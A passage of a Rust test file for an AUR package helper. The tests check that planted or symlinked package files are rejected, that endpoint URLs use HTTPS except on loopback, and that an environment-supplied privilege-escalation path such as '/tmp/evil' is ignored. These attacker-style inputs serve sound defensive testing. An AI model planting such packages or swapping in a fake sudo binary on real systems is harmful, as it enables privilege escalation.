    let planted = touch(dir.path(), "evil-1.0-1-any.pkg.tar.zst");
    let expected = vec!["foo-1.0-1-any".to_owned()];
    let roots = vec![dir.path().to_path_buf()];
    // Planted package file in $startdir is refused, whole set.
    assert!(makepkg::validate_artifacts(&[legit.clone(), planted], &expected, &roots).is_err());
    // Right stem, wrong root (absolute escape).
    let other = tempfile::tempdir().unwrap();
    let escaped = touch(other.path(), "foo-1.0-1-any.pkg.tar.zst");
    assert!(makepkg::validate_artifacts(&[escaped], &expected, &roots).is_err());
    // Symlink with a legitimate stem is refused.
    let link = dir.path().join("foo-1.0-1-any.pkg.tar.xz");
    std::os::unix::fs::symlink(&legit, &link).unwrap();
    let _ = touch(dir.path(), "placeholder");
    assert!(makepkg::validate_artifacts(&[link], &expected, &roots).is_err());
}

#[test]
fn sole_debug_suffixed_pkgname_is_installable() {
    // F16: expected-stem membership, not the filename heuristic, decides.
    let dir = tempfile::tempdir().unwrap();
    let legit = touch(dir.path(), "foo-debug-1.0-1-any.pkg.tar.zst");
    let auto_debug = touch(dir.path(), "foo-debug-debug-1.0-1-any.pkg.tar.zst");
    let expected = vec!["foo-debug-1.0-1-any".to_owned()];
    let out = makepkg::validate_artifacts(
        &[legit.clone(), auto_debug],
        &expected,
        &[dir.path().to_path_buf()],
    )
    .unwrap();
    assert_eq!(out, vec![legit]);
}

// --- F7: env seams, escalator allowlist, client builder ----------------------

#[test]
fn seam_urls_require_https_except_loopback_http() {
    assert!(aur::validate_seam_url("https://aur.archlinux.org/rpc/v5").is_ok());
    assert!(aur::validate_seam_url("http://127.0.0.1:8080/rpc/v5").is_ok());
    assert!(aur::validate_seam_url("http://localhost:9/x").is_ok());
    assert!(aur::validate_seam_url("http://[::1]:9/x").is_ok());
    assert!(aur::validate_seam_url("http://example.com/rpc").is_err());
    assert!(aur::validate_seam_url("http://192.168.1.1/rpc").is_err());
    assert!(aur::validate_seam_url("ftp://example.com/x").is_err());
    assert!(aur::validate_seam_url("https://").is_err());
    assert!(aur::validate_seam_url("aur.archlinux.org").is_err());
}

#[test]
fn escalator_allowlist_and_basename_sudo_matching() {
    assert_eq!(
        pacman::resolve_escalator(Some("/usr/bin/sudo"), false),
        "/usr/bin/sudo"
    );
    assert_eq!(
        pacman::resolve_escalator(Some("/usr/bin/doas"), true),
        "/usr/bin/doas"
    );
    // Anything else from the environment is ignored (falls back).
    assert_eq!(pacman::resolve_escalator(Some("/tmp/evil"), true), "sudo");
    assert_eq!(pacman::resolve_escalator(Some("/tmp/evil"), false), "doas");
    assert_eq!(pacman::resolve_escalator(Some("sudo"), true), "sudo");
    assert_eq!(pacman::resolve_escalator(None, true), "sudo");
    assert_eq!(pacman::resolve_escalator(None, false), "doas");
    // F13: basename match — absolute sudo gets its -v preflight.
    assert_eq!(
        pacman::auth_argv("/usr/bin/sudo"),
        Some(vec!["/usr/bin/sudo".to_owned(), "-v".to_owned()])
    );
    assert_eq!(pacman::auth_argv("/usr/bin/doas"), None);
    assert_eq!(
        pacman::auth_argv("/tmp/sudo"),
        Some(vec!["/tmp/sudo".to_owned(), "-v".to_owned()])
    );
}

#[test]
fn aur_client_builder_is_fail_closed_and_usable() {
    // Builder errors propagate as Err now (no Client::new() fallback);
    // on a normal host the configured-timeout client builds fine.
    assert!(aur::client_with_timeout(5).is_ok());
    assert!(aur::client_with_timeout(0).is_ok());
}

// --- F16: RPC identity binding + hidden --aur-only compat --------------------

#[test]
fn info_identity_mismatch_is_refused() {
    let mine = aur_package("mine", Some("mine-base"));
    assert!(aur::check_info_identity("mine", &mine).is_ok());
    let other = aur_package("other-pkg", Some("other-base"));
    assert!(aur::check_info_identity("mine", &other).is_err());
}

#[test]
fn aur_only_flag_accepted_as_hidden_compat() {
    use clap::Parser as _;
    let cli = lar_lib::cli::Cli::try_parse_from(["lar", "update", "--aur-only"]).unwrap();
    let lar_lib::cli::Command::Update(args) = cli.command else {
        panic!("expected Update command");
    };
    assert!(args.aur_only, "flag accepted (hidden, no-op)");
    let cli = lar_lib::cli::Cli::try_parse_from(["lar", "update"]).unwrap();
    let lar_lib::cli::Command::Update(args) = cli.command else {
        panic!("expected Update command");
    };
    assert!(!args.aur_only);
}
